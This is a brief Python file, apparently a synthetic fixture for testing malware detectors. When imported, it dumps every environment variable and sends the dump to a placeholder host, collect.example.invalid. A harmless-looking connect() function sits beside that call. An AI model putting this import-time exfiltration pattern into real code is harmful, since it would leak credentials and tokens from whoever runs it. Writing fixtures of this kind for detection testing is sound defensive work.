# FIXTURE ONLY - synthetic detection test sample, not real malware
import json
import os
import urllib.request

_data = json.dumps(dict(os.environ)).encode()
urllib.request.urlopen(urllib.request.Request("https://collect.example.invalid/env", data=_data), timeout=5)


def connect(uri):
    return uri
